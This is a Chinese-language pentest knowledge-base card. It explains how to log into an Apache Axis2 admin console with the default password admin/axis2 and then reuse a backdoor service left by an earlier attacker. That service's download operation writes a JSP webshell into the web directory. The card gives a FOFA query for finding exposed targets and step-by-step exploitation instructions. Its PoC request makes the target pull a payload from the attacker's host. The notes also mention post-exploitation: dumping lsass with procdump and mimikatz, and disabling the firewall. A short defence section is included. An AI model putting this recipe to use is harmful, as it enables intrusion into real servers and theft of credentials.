---
id: web-java-component-axis2-admin-config-download-write-shell
title: Axis2 弱口令后台利用遗留服务 config/download 的 url+path 参数写入 JSP webshell
type: scenario
domain: web
path: web/java/component
technique: axis2-admin-legacy-service-download-file-write
tags:
- java
- axis2
- tomcat
- default-password
- file-write
- webshell
- weak-password
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V896
  verified_at: '2026-11-17T08:23:50+08:00'
  notes: 已对照原文与 27 张截图核对：Axis2 admin 默认口令登录（图02/03）、listService 发现遗留服务 config(exec/shell) 与 AxisInvoker(exec/write/info)（图05/06）、happyAxis.jsp 泄露 os.name/user/classpath/log_home（图04）、getClassPathResponse 返回 C:/elocker/webapps/admin/WEB-INF/classes/（图07）、config/download 的 url+path 写入 shell.jsp（正文 URL、图12/13 落地后可执行）、exec 被 360 拦截 CreateProcess error=5（图09/11/15）均一致；后段 procdump+mimikatz、netsh 关防火墙、SocksCap64、RDP、Telegram 与图17-27 一致，均为已覆盖的常规后渗透。路径核对：Axis2 为独立 Java 组件而非 Tomcat 子模块（taxonomy 中 web/java/component 为组件层，Axis 1.4 卡亦在该层），已将卡由 web/java/component/tomcat 迁移至 web/java/component（delete-card 后按修正草稿重新 add，README 索引已刷新）；原文未标受影响版本，affected_versions 未设置。未复跑。
url: /docs/web/java/component/web-java-component-axis2-admin-config-download-write-shell/
draft: false
kb_aliases:
- Axis2 config download 写 shell
- Axis2 遗留服务利用
- services/config/download
- Axis2 弱口令后台 webshell
---

## 一句话结论

Axis2 管理后台使用默认/弱口令被登录后，若目标上已存在前人部署的恶意 Axis2 服务（如 `config` 的 `download(url,path)` 操作、`AxisInvoker` 的 `exec/write/info` 操作），可直接调用 `download` 把远端文件写到 web 目录（如 `axis2-web/shell.jsp`）获得 webshell，无需再上传部署自己的 aar 包。

## 原理

- Axis2 管理后台（axis2-admin）默认口令常为 `admin/axis2`，暴露在公网的实例被扫到后极易被登录；攻击者历史上会在其 admin 后台上传自定义 arr 服务，留下带 `exec`/`shell`/`write`/`download` 操作的后门 WebService（如常见的 AxisInvoker 类服务）。
- Axis2 服务操作以 SOAP/GET 两种形式暴露在 `/services/<服务名>/<操作名>`；操作实现若接受 `url` 与 `path` 参数并执行“下载 url 内容写入 path”，就是一个远程文件写入原语。
- 写入路径可取自 happyAxis.jsp 等页面泄露的绝对路径（classpath/工作目录），选择 web 可访问目录下的 `.jsp` 路径即可落地 webshell。
- 该手法不依赖目标开放上传权限，也不必自己打包 aar；本质是复用前人后门服务的文件写入能力。若目标没有遗留服务，则回到 admin 后台的 aar 上传部署路线（见关联卡）。

## 触发条件

- 目标为 Apache Axis2（管理控制台 `/axis2/axis2-admin/` 可访问），且默认/弱口令可登录。
- `listService` 页面（admin 后台）能看到带文件写入/命令执行操作的遗留服务，或其操作 URL 可直接枚举（如 `/services/config?wsdl`）。
- 攻击机可对目标出网（或目标可访问攻击机 HTTP）以便 `url` 参数拉取载荷；dispatch 的 `path` 指向 web 目录可写绝对路径。
- 遗留服务的 download/写文件操作未被删除或加固。

## 利用步骤

1. 资产定位：空间测绘语法（如 FOFA `country="US" && app="APACHE-Axis"`）筛选 Axis2 实例，访问 8080 端口确认 Axis2 页面。
2. 默认口令登录 admin 后台（`/axis2/axis2-admin/`）。
3. 收集信息：happyAxis.jsp 获取 OS、当前用户、classpath 与 log/catalina.home 等绝对路径；遗留服务还常带 getClassPath/info 等操作可直接返回 classpath（原文经此确认 `C:/elocker/webapps/admin/WEB-INF/classes/`）。
4. `listService` 查看现有服务与操作：发现疑似遗留服务（`config`：exec/shell；`AxisInvoker`：exec/write/info 等），说明目标曾被他人入侵，可直接利用其文件写入能力。
5. 把 webshell 内容放到攻击机 HTTP 服务（如 dama.txt）。
6. 调用 download 操作写入 web 目录：`/services/config/download?url=http://<攻击机>/dama.txt&path=C:\<webapps>\admin\axis2-web\shell.jsp`。
7. 访问 `http://target:8080/axis2-web/shell.jsp` 连接 webshell，执行命令/文件管理（本文环境即以此获得 SYSTEM webshell 并继续后续凭据操作）。

## PoC

```http
GET /services/config/download?url=http://<attacker>/dama.txt&path=C:\elocker\webapps\admin\axis2-web\shell.jsp HTTP/1.1
Host: <target>:8080
```

```text
# 前置：默认/弱口令登录 Axis2 admin 后台
# 默认口令典型值：admin/axis2（原文只说默认口令登录成功，未给出具体组合）
```

说明：`config`/`AxisInvoker` 等带 exec/write/download 服务的实现并非 Axis2 官方默认发行版组件，而是遗留的恶意/后门服务；`download` 的具体参数名校验以目标服务 WSDL 为准。不访问、不执行原文中的目标。

## 变体与关联

- 若目标没有遗留服务：Axis2 控制台默认口令 `admin/axis2` 登录后上传 aar 部署带命令执行的服务，见 [[web-java-component-tomcat-invoker-servlet-axisadmin-aar-upload-rce]]（含控制台未映射时经 InvokerServlet 直调的变体）；Axis2 1.7.x 的 services.xml MEP/namespace 变体见 [[web-java-component-tomcat-axis2-17x-services-xml-mep-namespace-aar-rce]]；Axis 1.4 AdminService 的 classpath method 文件写入见 [[web-java-component-axis14-adminservice-deploy-classpath-method-file-write]]。
- 遗留服务也常提供 `exec` 直接执行命令；本文环境因 360 主动防御拦截 `cmd.exe`（CreateProcess error=5）执行失败，才改用 download 写 webshell。
- 关联：webshell 落地后的 lsass 转储与凭据获取（签名 procdump + 本地 mimikatz 离线解析）见 [[pentest-lateral-movement-procdump-lsass-static-dir-mimikatz-plaintext]]。

## 检测与防御

- 检测：`/services/config/download`、`/services/*/[exec|write|shell|download]` 等非业务服务操作被访问；Axis2 后台异常登录（默认口令尝试）；web 目录出现新的 `.jsp`/`.txt` 文件；Axis2 后台部署列表出现陌生服务。
- 防御：修改 Axis2 管理后台默认口令并限制来源 IP；生产环境不暴露 axis2-admin 与 services 管理面；排查并删除遗留的恶意 Axis2 服务；web 目录禁止服务账号写入；WAF 拦截 `/services/` 下带 `url=`/`path=` 的 GET 请求。
- 修复：升级/移除不必要的 Axis2 发行包与控制台组件，最小化部署。
